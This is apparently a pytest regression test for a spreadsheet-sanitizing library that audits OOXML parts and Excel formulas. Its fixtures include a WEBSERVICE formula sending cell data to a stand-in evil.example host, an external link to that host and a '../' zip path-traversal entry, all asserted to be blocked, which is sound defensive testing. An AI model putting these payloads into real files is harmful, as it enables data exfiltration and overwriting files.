from __future__ import annotations

from pathlib import Path

import pytest
from sandbox_mcp.sandbox_helpers import cells, excel_report, tables


def test_binary_parts_large_exports_relationships_dates_and_formulas(tmp_path: Path) -> None:
    """Opus 5.6 final re-check regressions: H1 (printerSettings/.odttf), H2 (20k rows), H3 (.rels worksheet +
    unreadable PK fail-closed), M1 (datetime64/timedelta64 arrays), M2 (MultiIndex drop=False), M3 (column ranges),
    M4 (_xlfn._xlws./#N/A/INDEX:INDEX/5k chars), M5 (raw 0.0x + cross-sheet ref), and Lows."""
    import io
    import zipfile
    from datetime import datetime

    import pandas as pd
    from sandbox_mcp.office.audit import xlsx_parts
    from sandbox_mcp.office.formulas import new_functions, safety
    from sandbox_mcp.office.sanitizing import parts as office_parts
    from sandbox_mcp.office.zip_files import parts

    ct_bin = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.printerSettings"/>'
        b'<Default Extension="odttf" ContentType="application/vnd.openxmlformats-officedocument.obfuscatedFont"/>'
        b'<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
        b"</Types>"
    )
    ok_sheet = b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>SUM(B1:B5)</f></c></row></sheetData></worksheet>'
    assert (
        xlsx_parts._audit_xlsx_xml_formulas(
            {
                "[Content_Types].xml": ct_bin,
                "xl/printerSettings/printerSettings1.bin": b"\x00\x01\x02\xffbinary-printer-blob",
                "word/fonts/font1.odttf": b"\x00\xfe\xed\xfabinary-font",
                "xl/worksheets/sheet1.xml": ok_sheet,
            }
        )
        == []
    )

    big_path = tmp_path / "big20k.xlsx"
    big_df = pd.DataFrame({"A": range(20_000), "B": [1.5] * 20_000, "C": [2.5] * 20_000, "D": [3.5] * 20_000})
    excel_report.write_excel(str(big_path), {"Big": big_df})
    big_bytes = big_path.read_bytes()
    big_parts = parts._read_zip_parts(
        big_bytes,
        max_input_bytes=100_000_000,
        max_entries=10_000,
        max_entry_bytes=150_000_000,
        max_total_bytes=250_000_000,
        max_ratio=1_000,
    )
    assert xlsx_parts._audit_xlsx_xml_formulas(big_parts) == []

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("https://evil.example/"&amp;A2)</f></c></row></sheetData></worksheet>'.encode()
    assert xlsx_parts._audit_xlsx_xml_formulas({"xl/s.rels": evil_sheet})
    ext_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="https://evil.example/x.xlsx" TargetMode="External"/>'
        b"</Relationships>"
    )
    assert office_parts._sanitize_ooxml_parts({"xl/_rels/workbook.xml.RELS": ext_rels})
    trav_buf = io.BytesIO()
    with zipfile.ZipFile(trav_buf, "w") as zf:
        zf.writestr("../evil.txt", "boom")
    with pytest.raises(ValueError, match="unsafe path"):
        parts._read_zip_parts(trav_buf.getvalue(), max_input_bytes=100_000_000)

    d_df = pd.DataFrame(
        {"d": pd.to_datetime(["2026-01-01", "2026-02-01"]), "td": pd.to_timedelta(["1 days", "2 days"])}
    )
    rep = excel_report.ExcelReport("Types")
    ws = rep.add_sheet("T\x00\x0b1")
    hdr, _ = rep.add_table(ws, {"d": d_df["d"].values, "td": d_df["td"].values})
    assert ws.cell(row=hdr + 1, column=1).value == datetime(2026, 1, 1, 0, 0)
    assert isinstance(ws.cell(row=hdr + 1, column=2).value, str)

    mi_df = pd.DataFrame(
        {"Fund": ["F1", "F2"], "Name": ["A", "B"], "Debt": [30.0, 60.0], "Eb": [10.0, 20.0]}
    ).set_index(["Fund", "Name"], drop=False)
    mi_cols, _ = tables._tabularize(mi_df)
    assert mi_cols == ["Fund", "Name", "Debt", "Eb"]

    long_expr = "=" + "+".join(["A1"] * 1_600)
    assert len(long_expr) > 4_000
    for good in (
        "=SUM(Table1[[Q1]:[Q4]])",
        "=SUM(Table1[])",
        "=_xlfn._xlws.FILTER(A1:B10,B1:B10>0)",
        "=_xlfn._xlws.SORT(A1:B10,1,1)",
        "=IF(ISODD(ROW()),RAND(),RANDBETWEEN(1,10))",
        "=IF(TRUE(),#N/A,LINEST(B1:B5,A1:A5))",
        "=SUM(INDEX(A1:B5,1,1):INDEX(A1:B5,5,2))",
        "=NETWORKDAYS.INTL(A1,B1,1)",
        long_expr,
    ):
        assert cells.Formula(good).expr == good
        assert safety.is_safe_excel_formula(good), (
            f"blocked: {good[:60]} ({safety.explain_unsafe_excel_formula(good)})"
        )
    assert safety.is_safe_excel_formula("Sheet1!#REF!", require_leading_equals=False)
    assert (
        new_functions._normalize_xlfn_formula("=FILTER(A1:A5,A1:A5>0)")
        == "=_xlfn._xlws.FILTER(A1:A5,A1:A5>0)"
    )
    assert new_functions._normalize_xlfn_formula("=NETWORKDAYS.INTL(A1,B1,1)") == "=NETWORKDAYS.INTL(A1,B1,1)"

    hdr_m5, end_m5 = rep.add_table(
        ws,
        [
            {"Item": "A", "Val": 10.0, "Mult": 3.0, "Scaled": None},
            {"Item": "B", "Val": 20.0, "Mult": 2.0, "Scaled": None},
        ],
        formats={"Mult": "0.0x", "Scaled": "%"},
        formulas={"Scaled": "=B{r}/Rates!C{r}"},
        total_row=True,
    )
    assert ws.cell(row=end_m5, column=2).value == f"=SUM(B{hdr_m5 + 1}:B{end_m5 - 1})"
    assert ws.cell(row=end_m5, column=3).value is None
    assert ws.cell(row=end_m5, column=4).value is None

    vc_cols, vc_rows = tables._tabularize(pd.Series(["a", "b", "a"]).value_counts())
    assert len(vc_cols) == 2 and len(vc_rows) == 2
    circ: dict[str, object] = {}
    circ["self"] = circ
    assert isinstance(cells._safe_cell_value(circ), str)
